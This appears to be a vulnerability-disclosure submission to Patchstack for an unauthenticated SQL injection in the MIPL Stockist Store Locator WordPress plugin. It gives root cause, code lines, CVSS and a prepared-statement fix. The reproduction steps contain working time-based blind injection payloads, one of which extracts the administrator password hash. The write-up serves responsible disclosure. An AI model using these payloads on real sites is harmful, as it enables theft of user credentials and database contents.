# Patchstack submission — field-by-field paste text (patchstack.com/database/report)

> ✅ **Scope check.** This one fits the standard program much better than the LA-Studio SSRF:
> - **Vulnerability type = SQL Injection** — an accepted class.
> - **Pre-requisite = Unauthenticated** — accepted (standard program takes Unauthenticated /
>   Subscriber / Customer). The only reproduction dependency is a WordPress nonce that is a
>   public CSRF token any anonymous visitor can read from the store-locator page (it is *not*
>   an authentication requirement), so the correct pre-requisite is Unauthenticated.
> - Still: withhold the public PoC until a vendor patch or ~90-day grace.

The form takes each field separately. Paste each value into the matching field.

---

## Submitter info

**Submitter name or alias**
```
[your name or handle]
```

**Contact e-mail**
```
[your email]
```

**Website** (optional)
```
(leave blank or your site)
```

## Submission info

**Component type** (dropdown)
```
WordPress plugin
```

**Affected component**
```
MIPL Stockist Store Locator
```

**Component slug**
```
mipl-stockist-store-locator
```

**Component link**
```
https://wordpress.org/plugins/mipl-stockist-store-locator/
```

**Prefix** (dropdown)
```
≤ (Less than or equal)
```

**Affected version(s)**
```
1.3.4
```

## Vulnerability info

**Pre-requisite** (dropdown — lowest role needed)
```
Unauthenticated
```

**OWASP 2021: Vulnerability class** (dropdown)
```
A03:2021 – Injection
```

**OWASP 2021: Vulnerability type** (dropdown — pick SQL Injection under A03)
```
SQL Injection (SQLi)
```

**Vulnerability title** (if the form asks for one)
```
MIPL Stockist Store Locator <= 1.3.4 - Unauthenticated SQL Injection via store distance search
```

**Vulnerability description** — keep to 1–2 sentences
```
MIPL Stockist Store Locator (<= 1.3.4) passes the store-search distance and coordinate
parameters through sanitize_text_field(wp_unslash()) — which strips WordPress's magic-quotes
without escaping SQL — and concatenates them directly into a $wpdb->get_col() query, allowing an
unauthenticated attacker to perform blind SQL injection and read arbitrary database data
(e.g. user password hashes).
```

**How to reproduce** (Markdown supported)
```
Preconditions (typical for a deployed store locator): the [mipl_stockist_store_locator]
shortcode is placed on a public page, and at least one store exists (so the search query
returns a row for the injected HAVING/SELECT expression to evaluate).

1. Unauthenticated, GET a page containing the store-locator shortcode and copy the
   `mipl_sl_filter_nonce` value from the search form. WordPress nonces for logged-out visitors
   are identical for everyone, so this is a public CSRF token, not an authentication step.

2. Send the following unauthenticated POST to any front-end URL (a time-based blind payload):

       POST / HTTP/1.1
       Host: <target>
       Content-Type: application/x-www-form-urlencoded

       mipl_action=miplsl_load_store&mipl_sl_filter_nonce=<NONCE>
       &mipl_sl_current_location_latitude=40.0&mipl_sl_current_location_longitude=10.0
       &mipl_sl_distance=999999' AND SLEEP(5)-- -

   The response is delayed ~5 seconds, versus an immediate response for a benign
   `mipl_sl_distance=50`, confirming SQL execution.

3. Escalate to data extraction with a conditional time-based payload, e.g. bit-by-bit:

       mipl_sl_distance=999999' AND IF(ASCII(SUBSTRING((SELECT user_pass FROM wp_users WHERE ID=1),1,1))>78, SLEEP(5), 0)-- -

Lab verification (local Docker, plugin 1.3.4): the benign request returned in 0.09s and the
`SLEEP(5)` payload in ~5s. A binary-search extraction script recovered, fully unauthenticated:
@@version = 8.0.46, CURRENT_USER() = wordpress@%, the administrator user_login = "admin", and
the administrator user_pass hash ($wp$2y$10$/Ym5uUQiUV0xuo...). Verified against the actual plugin.
```

## Additional

**Additional information** (optional — root cause, privilege boundary, CVSS, fix)
```
Vulnerable file: include/class-mipl-stockist-stores.php  (method mipl_get_stores_html)

Registration (mipl-stockist-store-locator.php:160): the handler is added to `init` when the
request carries POST mipl_action=miplsl_load_store, so it runs on any front-end URL for
unauthenticated visitors.

Guard (class-mipl-stockist-stores.php:310): only a nonce check
  wp_verify_nonce($_POST['mipl_sl_filter_nonce'], 'mipl_sl_filter_action')
There is NO capability / is_user_logged_in check. For logged-out users the nonce is emitted in
the public [mipl_stockist_store_locator] search form and is identical for all anonymous users,
so it does not constitute an authentication boundary.

Tainted inputs (class-mipl-stockist-stores.php:318-320):
  $distance  = sanitize_text_field(wp_unslash($_POST['mipl_sl_distance']));
  $latitude  = sanitize_text_field(wp_unslash($_POST['mipl_sl_current_location_latitude']));
  $longitude = sanitize_text_field(wp_unslash($_POST['mipl_sl_current_location_longitude']));

Sink (class-mipl-stockist-stores.php:352-355) — unescaped concatenation into a quoted query:
  $query = "SELECT post_id, ( $unit * acos ( cos ( radians('$latitude') ) * cos( radians(`latitude`) )
          * cos( radians(`longitude`) - radians('$longitude') ) + sin ( radians('$latitude') )
          * sin( radians(`latitude`) ) ) ) AS `distance`
          FROM `$sl_table_name` HAVING distance < '$distance' ORDER BY `distance`";
  $nearest_store_ids = $wpdb->get_col($query);

Root cause: wp_unslash() removes the WordPress magic-quotes layer and sanitize_text_field() does
NOT escape SQL, so the raw single quote reaches the quoted SQL string and breaks out. All three
parameters are injectable; mipl_sl_distance gives the cleanest HAVING breakout. ($unit is a fixed
float from the km/mile option and is not attacker-controlled.)

CWE: CWE-89 (SQL Injection)
CVSS 3.1: 7.5 (High) — CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N
  (blind read of the entire database, incl. wp_users password hashes and secret keys)

Suggested remediation: use prepared statements / numeric casts (these values are numeric):
  $latitude  = (float) $_POST['mipl_sl_current_location_latitude'];
  $longitude = (float) $_POST['mipl_sl_current_location_longitude'];
  $distance  = (float) $_POST['mipl_sl_distance'];
  $query = $wpdb->prepare(
    "SELECT post_id, ( %f * acos( cos( radians(%f) ) * cos( radians(`latitude`) )
       * cos( radians(`longitude`) - radians(%f) ) + sin( radians(%f) ) * sin( radians(`latitude`) ) ) )
       AS distance FROM `{$sl_table_name}` HAVING distance < %f ORDER BY distance",
    $unit, $latitude, $longitude, $latitude, $distance);
  $nearest_store_ids = $wpdb->get_col($query);
Do not use sanitize_text_field for SQL context. Consider a capability check if the endpoint is
not intended for anonymous use.

References:
- https://cwe.mitre.org/data/definitions/89.html
- https://developer.wordpress.org/reference/classes/wpdb/prepare/
```

**Upload or drop files** (optional)
```
(optional) attach the extraction PoC (poc/mipl_sqli_poc.py) or a short video. Free plugin — no
premium archive needed.
```

---

## Pre-submit checklist
- [ ] Fill in Submitter name/email
- [ ] Confirm affected version prefix (≤ 1.3.4) still matches the latest release at submission time
- [ ] Keep the public PoC withheld until vendor patch or ~90-day grace
- [ ] Optionally also file with WPScan (security@wpscan.com) and/or request a MITRE CVE
- [ ] Full internal write-up: reports/mipl-stockist-store-locator_1.3.4_SQLi.md
```
